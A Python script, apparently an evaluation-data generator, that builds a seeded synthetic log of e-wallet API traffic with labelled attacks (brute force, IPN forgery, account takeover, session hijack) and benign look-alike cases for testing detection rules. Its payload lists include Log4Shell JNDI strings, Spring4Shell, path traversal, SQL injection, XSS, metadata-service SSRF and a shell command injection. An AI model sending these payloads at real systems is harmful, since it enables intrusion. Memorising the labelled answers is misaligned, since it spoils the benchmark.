"""Sinh bộ log đánh giá cố định (~50.000 dòng, ~2% tấn công, có ca khó). Seed cố định -> luôn ra cùng một file.

Mỗi dòng có `label`: id tấn công ("atk-<loại>-<n>"), id ca khó ("hard-<loại>-<n>") hoặc null.
Agent KHÔNG được đọc `label`; run_eval.py bỏ trường này trước khi đưa vào rule/LLM.

Chạy: python eval/gen_dataset.py [đường_dẫn_ra]
"""
from __future__ import annotations

import json
import random
import sys
from datetime import datetime, timedelta
from pathlib import Path

SEED = 20261123
START = datetime(2026, 11, 20, 0, 0, 0)
DEVICES = ["Samsung Galaxy A54 / Android 14", "iPhone 13 / iOS 17.5", "Xiaomi Redmi Note 12 / Android 13",
           "OPPO A78 / Android 13", "iPhone 15 Pro / iOS 18.1", "vivo Y36 / Android 14"]
EMU = ["Android SDK built for x86 / emulator-5554", "Genymotion Google Pixel 3 / Android 10", "LDPlayer 9 / Android 9"]


def main(out: Path) -> None:
    r = random.Random(SEED)
    users = {f"user{i:04d}": {"dev": r.choice(DEVICES), "ip": f"113.{160 + i % 30}.{(i * 7) % 250}.{(i * 13) % 250 + 2}",
                              "bal": r.choice([500_000, 1_200_000, 3_500_000, 8_000_000, 15_000_000])} for i in range(1, 2001)}
    names = list(users)
    ev: list[dict] = []

    def add(t, **kw):
        base = {"ts": t, "user": "", "ip": "", "device": "", "method": "POST", "endpoint": "", "status": 200, "result": "success",
                "event_type": "other", "extra": {}, "label": None}
        base.update(kw)
        ev.append(base)

    def login(t, u, ok=True, dev=None, ip=None, label=None, new_device=None):
        info = users.get(u, {"dev": dev, "ip": ip})
        d, i = dev or info["dev"], ip or info["ip"]
        nd = (d != info["dev"]) if new_device is None else new_device
        add(t, user=u, ip=i, device=d, endpoint="/api/login", event_type="login", status=200 if ok else 401,
            result="success" if ok else "fail", extra={"new_device": nd, "new_ip": i != info["ip"]} if ok else {}, label=label)

    # ---------------- traffic nền ~ 46.000 dòng
    t = START
    order_n = 100000
    while len(ev) < 46000:
        t += timedelta(seconds=r.uniform(0.3, 3.2) * (2.5 if 0 <= t.hour < 6 else 1))
        x = r.random()
        u = r.choice(names)
        if x < 0.55:
            login(t, u)
            add(t + timedelta(seconds=1), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/api/me", event_type="balance")
            if r.random() < 0.3:
                amt = r.choice([20_000, 50_000, 100_000, 200_000])
                add(t + timedelta(seconds=8), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
                    extra={"amount": amt, "balance_before": users[u]["bal"]})
        elif x < 0.80:
            order_n += 1
            add(t, ip="210.245.31.10", device="MoMo-IPN/2.0", endpoint="/merchant/ipn", event_type="ipn", status=204,
                extra={"sig_valid": True, "amount_match": True, "merchant": f"MOMOSHOP{r.randint(1, 20):02d}", "order": f"ORD{order_n}"})
        elif x < 0.95:
            oid = f"ORD{r.randint(100000, order_n)}"
            add(t, user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint=f"/api/orders/{oid}", event_type="order_view",
                status=200 if r.random() > 0.05 else 404, result="success")
        else:
            login(t, u, ok=False)  # gõ sai lẻ tẻ

    span = (t - START).total_seconds()

    def at() -> datetime:
        return START + timedelta(seconds=r.uniform(600, span - 900))

    # ---------------- ca khó (không phải tấn công)
    for k in range(40):  # người thật quên mật khẩu
        u, t0 = r.choice(names), at()
        n = r.randint(5, 7)
        for j in range(n):
            login(t0 + timedelta(seconds=25 * j + r.uniform(0, 10)), u, ok=False, label=f"hard-forgot-{k}")
        login(t0 + timedelta(seconds=25 * n + 30), u, ok=True, label=f"hard-forgot-{k}")
    for k in range(40):  # merchant gửi lại IPN hợp lệ
        t0, mo = at(), f"ORD9{k:05d}"
        for j in range(3):
            add(t0 + timedelta(seconds=2 * j), ip="210.245.31.10", device="MoMo-IPN/2.0", endpoint="/merchant/ipn", event_type="ipn", status=204,
                extra={"sig_valid": True, "amount_match": True, "duplicate": j > 0, "merchant": "MOMOSHOP07", "order": mo}, label=f"hard-ipnretry-{k}")
    for k in range(30):  # đổi điện thoại thật, chuyển ít tiền
        u, t0 = r.choice(names), at()
        nd = r.choice([d for d in DEVICES if d != users[u]["dev"]])
        login(t0, u, dev=nd, label=f"hard-newphone-{k}")
        add(t0 + timedelta(seconds=40), user=u, ip=users[u]["ip"], device=nd, endpoint="/api/beneficiaries", event_type="beneficiary_add", label=f"hard-newphone-{k}")
        add(t0 + timedelta(seconds=80), user=u, ip=users[u]["ip"], device=nd, endpoint="/api/transfer", event_type="transfer",
            extra={"amount": 100_000, "balance_before": users[u]["bal"]}, label=f"hard-newphone-{k}")

    # ---------------- tấn công (~2%)
    for k in range(10):  # dò mật khẩu nhanh
        ip, t0, lab = f"203.0.113.{10 + k}", at(), f"atk-brute_force-{k}"
        for j in range(45):
            login(t0 + timedelta(seconds=j * r.uniform(0.3, 1.0)), r.choice(names), ok=False, dev="python-requests/2.31", ip=ip, label=lab)
    for k in range(6):  # dò mật khẩu chậm, nhiều tài khoản (password spraying)
        ip, t0, lab = f"203.0.113.{100 + k}", at(), f"atk-brute_force-s{k}"
        for j in range(8):
            login(t0 + timedelta(seconds=30 * j), names[(k * 50 + j * 7) % len(names)], ok=False, dev="Mozilla/5.0", ip=ip, label=lab)
    for k in range(10):  # giả mạo IPN
        ip, t0, lab = f"198.51.100.{10 + k}", at(), f"atk-ipn_forgery-{k}"
        for j in range(8):
            add(t0 + timedelta(seconds=3 * j), ip=ip, device="curl/8.4", endpoint="/merchant/ipn", event_type="ipn", status=400, result="fail",
                extra={"sig_valid": False, "merchant": f"MOMOSHOP{k + 1:02d}", "order": f"ORD{100000 + j}"}, label=lab)
    for k in range(10):  # dò ID đơn hàng
        u, ip, t0, lab = r.choice(names), f"203.0.113.{150 + k}", at(), f"atk-idor_enumeration-{k}"
        for j in range(30):
            add(t0 + timedelta(seconds=j * 0.8), user=u, ip=ip, device="Postman/10.24", method="GET", endpoint=f"/api/orders/ORD{100000 + j}",
                event_type="order_view", status=403 if r.random() < 0.9 else 200, result="fail", label=lab)
    payloads = ["/api/me?q=${jndi:ldap://203.0.113.9/a}", "/api/login?class.module.classLoader.resources.x=1",
                "/api/payments/../../etc/passwd", "/api/payments/ORD1?id=1' OR '1'='1", "/api/payments/ORD2?q=<script>alert(1)</script>"]
    for k in range(8):  # dò khai thác lỗ hổng web
        ip, t0, lab = f"203.0.113.{200 + k}", at(), f"atk-exploit_attempt-{k}"
        for j in range(6):
            ep = payloads[(k + j) % len(payloads)]
            path, _, q = ep.partition("?")
            add(t0 + timedelta(seconds=2 * j), ip=ip, device="Mozilla/5.0 (compatible; scanner)", method="GET", endpoint=path,
                event_type="other", status=404, result="fail", extra={"query": q} if q else {}, label=lab)
    for k in range(15):  # chiếm tài khoản
        u, ip, t0, lab = r.choice(names), f"192.0.2.{10 + k}", at(), f"atk-account_takeover-{k}"
        emu = k < 11
        d = r.choice(EMU) if emu else r.choice(DEVICES)
        login(t0, u, dev=d, ip=ip, label=lab, new_device=True)
        add(t0 + timedelta(seconds=30), user=u, ip=ip, device=d, endpoint="/api/beneficiaries", event_type="beneficiary_add", label=lab)
        add(t0 + timedelta(seconds=60), user=u, ip=ip, device=d, endpoint="/api/transfer", event_type="transfer",
            extra={"amount": int(users[u]["bal"] * 0.95), "balance_before": users[u]["bal"]}, label=lab)

    # ---------------- tấn công lách ngưỡng (kiểm rule có bị hở không)
    for k in range(6):  # dò phân tán: botnet xoay IP, mỗi IP 1-2 lần, cùng nhắm một tài khoản
        u, t0, lab = r.choice(names), at(), f"atk-brute_force-d{k}"
        for j in range(8):
            login(t0 + timedelta(seconds=50 * j), u, ok=False, dev="Mozilla/5.0", ip=f"100.{64 + k}.{j}.{r.randint(2, 250)}", label=lab)
    for k in range(4):  # dò chậm: từng đợt 2 lần sai, cách nhau 6 phút
        ip, t0, lab = f"203.0.113.{60 + k}", at(), f"atk-brute_force-slow{k}"
        for j in range(18):
            login(t0 + timedelta(minutes=6 * (j // 2), seconds=j % 2), names[(k * 31 + j * 11) % len(names)], ok=False,
                  dev="python-requests/2.31", ip=ip, label=lab)
    for k in range(4):  # BOLA thật: API trả dữ liệu (200) nên không bị từ chối
        u, ip, t0, lab = r.choice(names), f"203.0.113.{170 + k}", at(), f"atk-idor_enumeration-ok{k}"
        for j in range(30):
            add(t0 + timedelta(seconds=j * 1.5), user=u, ip=ip, device="okhttp/4.12", method="GET", endpoint=f"/api/orders/ORD{110000 + j}",
                event_type="order_view", status=200, result="success", label=lab)
    for k in range(4):  # chiếm tài khoản rồi rút gần hết tiền về người thụ hưởng đã lưu sẵn
        u, ip, t0, lab = r.choice(names), f"192.0.2.{60 + k}", at(), f"atk-account_takeover-drain{k}"
        d = r.choice([x for x in DEVICES if x != users[u]["dev"]])
        login(t0, u, dev=d, ip=ip, label=lab, new_device=True)
        add(t0 + timedelta(seconds=45), user=u, ip=ip, device=d, endpoint="/api/transfer", event_type="transfer",
            extra={"amount": int(users[u]["bal"] * 0.9), "balance_before": users[u]["bal"]}, label=lab)
    obf = ["/api/me?q=%2524%257Bjndi%253Aldap%253A%252F%252Fx%252Fa%257D", "/api/payments/%252e%252e%252f%252e%252e%252fetc%252fpasswd",
           "/api/me?url=http://169.254.169.254/latest/meta-data/", "/api/me?cmd=;cat%20/etc/hosts"]
    for k in range(4):  # khai thác có mã hóa kép / làm rối
        ip, t0, lab = f"203.0.113.{220 + k}", at(), f"atk-exploit_attempt-obf{k}"
        for j in range(4):
            path, _, q = obf[(k + j) % 4].partition("?")
            add(t0 + timedelta(seconds=3 * j), ip=ip, device="Mozilla/5.0", method="GET", endpoint=path, event_type="other", status=404,
                result="fail", extra={"query": q, "ua": "${${lower:j}${::-n}di:ldap://203.0.113.9/x}"} if q else {}, label=lab)

    # ---------------- tài khoản nhận tiền lừa đảo và ca khó tương ứng (quỹ chung đã lưu từ trước)
    for k in range(6):
        acct, t0, lab = f"03881{k:05d}", at(), f"atk-money_mule-{k}"
        for j in range(4):
            u = names[(k * 97 + j * 13 + 7) % len(names)]
            tj = t0 + timedelta(minutes=12 * j)
            add(tj, user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/beneficiaries", event_type="beneficiary_add",
                extra={"account_no": acct}, label=lab)
            add(tj + timedelta(seconds=40), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
                extra={"amount": 1_500_000, "balance_before": users[u]["bal"], "to": acct}, label=lab)
    for k in range(6):  # thu quỹ lớp / tiền nhà: nhiều người chuyển cho người nhận đã lưu từ lâu
        acct, t0, lab = f"09770{k:05d}", at(), f"hard-sharedfund-{k}"
        for j in range(5):
            u = names[(k * 53 + j * 17 + 3) % len(names)]
            add(t0 + timedelta(minutes=30 * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
                extra={"amount": 200_000, "balance_before": users[u]["bal"], "to": acct}, label=lab)
    # ---------------- phiên bị đánh cắp và ca khó (đổi wifi sang 4G trên cùng máy)
    for k in range(6):
        u, t0, lab, sid = names[(k * 211 + 5) % len(names)], at(), f"atk-session_hijack-{k}", f"hj{k:06d}"
        add(t0, user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/login", event_type="login",
            extra={"sid": sid, "new_device": False, "new_ip": False}, label=lab)
        bad_ip, bad_dev = f"198.51.100.{120 + k}", "okhttp/4.9.3 (Linux; Android 11)"
        add(t0 + timedelta(minutes=3), user=u, ip=bad_ip, device=bad_dev, method="GET", endpoint="/api/me", event_type="balance", extra={"sid": sid}, label=lab)
        add(t0 + timedelta(minutes=4), user=u, ip=bad_ip, device=bad_dev, endpoint="/api/beneficiaries", event_type="beneficiary_add",
            extra={"sid": sid, "account_no": "9704229912345678"}, label=lab)
        add(t0 + timedelta(minutes=5), user=u, ip=bad_ip, device=bad_dev, endpoint="/api/transfer", event_type="transfer",
            extra={"sid": sid, "amount": 1_800_000, "balance_before": users[u]["bal"], "to": "9704229912345678"}, label=lab)
    for k in range(8):
        u, t0, lab, sid = names[(k * 157 + 11) % len(names)], at(), f"hard-netswitch-{k}", f"ns{k:06d}"
        add(t0, user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/login", event_type="login",
            extra={"sid": sid, "new_device": False, "new_ip": False}, label=lab)
        add(t0 + timedelta(minutes=6), user=u, ip=f"27.72.{k}.{40 + k}", device=users[u]["dev"], method="GET", endpoint="/api/me",
            event_type="balance", extra={"sid": sid}, label=lab)

    # ---------------- OTP: dò / dội mã, và ca khó (gõ nhầm OTP rồi nhập đúng)
    for k in range(6):
        u, t0, lab = names[(k * 131 + 9) % len(names)], at(), f"atk-otp_abuse-{k}"
        ip = f"198.51.100.{150 + k}"
        for j in range(5 if k % 2 else 0):
            add(t0 + timedelta(seconds=20 * j), user=u, ip=ip, device="Mozilla/5.0 (Linux; Android 12)", endpoint="/api/transfer", event_type="transfer",
                status=428, result="fail", extra={"reason": "step_up_otp_sent", "amount": 300_000}, label=lab)
        for j in range(4 + k % 3):
            add(t0 + timedelta(seconds=110 + 25 * j), user=u, ip=ip, device="Mozilla/5.0 (Linux; Android 12)", endpoint="/api/transfer", event_type="transfer",
                status=401, result="fail", extra={"reason": "otp_invalid", "amount": 300_000}, label=lab)
    for k in range(12):
        u, t0, lab = names[(k * 71 + 19) % len(names)], at(), f"hard-otptypo-{k}"
        for j in range(1 + k % 2):
            add(t0 + timedelta(seconds=15 * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
                status=401, result="fail", extra={"reason": "otp_invalid", "amount": 12_000_000}, label=lab)
        add(t0 + timedelta(seconds=45), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
            extra={"amount": 12_000_000, "balance_before": users[u]["bal"], "to": "0901112223", "otp_verified": True}, label=lab)
    # ---------------- lạm dụng tần suất API, và ca khó (mạng công ty nhiều người dùng chung IP)
    for k in range(4):
        ip, t0, lab = f"203.0.113.{230 + k}", at(), f"atk-api_abuse-{k}"
        for j in range(160):
            add(t0 + timedelta(milliseconds=250 * j), ip=ip, device="python-httpx/0.27", method="GET", endpoint="/api/me", event_type="balance",
                status=401, result="fail", extra={"query": f"page={j}"}, label=lab)
    for k in range(4):
        ip, t0, lab = f"118.70.{k}.10", at(), f"hard-officenat-{k}"
        for j in range(130):
            u = names[(k * 300 + j * 3) % len(names)]
            add(t0 + timedelta(milliseconds=400 * j), user=u, ip=ip, device=users[u]["dev"], method="GET", endpoint="/api/me", event_type="balance", label=lab)
    # ---------------- trang quản trị: tài khoản thường dò quyền, và ca khó (quản trị viên làm việc bình thường)
    for k in range(4):
        u, t0, lab = names[(k * 59 + 41) % len(names)], at(), f"atk-admin_abuse-{k}"
        for j in range(5):
            add(t0 + timedelta(seconds=12 * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/admin/overview",
                event_type="admin", status=403, result="fail", label=lab)
    for k in range(4):
        t0, lab = at(), f"hard-adminwork-{k}"
        for j in range(6):
            add(t0 + timedelta(minutes=1.5 * j), user="admin", ip="10.10.0.5", device="Chrome 130 / Windows 11", method="GET", endpoint="/admin/overview",
                event_type="admin", label=lab)

    ev.sort(key=lambda e: e["ts"])
    with out.open("w", encoding="utf-8") as f:
        for i, e in enumerate(ev, 1):
            e["id"] = i
            e["ts"] = e["ts"].isoformat()
            f.write(json.dumps(e, ensure_ascii=False) + "\n")
    n_atk = sum(1 for e in ev if (e["label"] or "").startswith("atk-"))
    print(f"Đã ghi {len(ev)} dòng ({n_atk} dòng tấn công = {n_atk / len(ev):.1%}) vào {out}")


if __name__ == "__main__":
    main(Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("dataset.jsonl"))
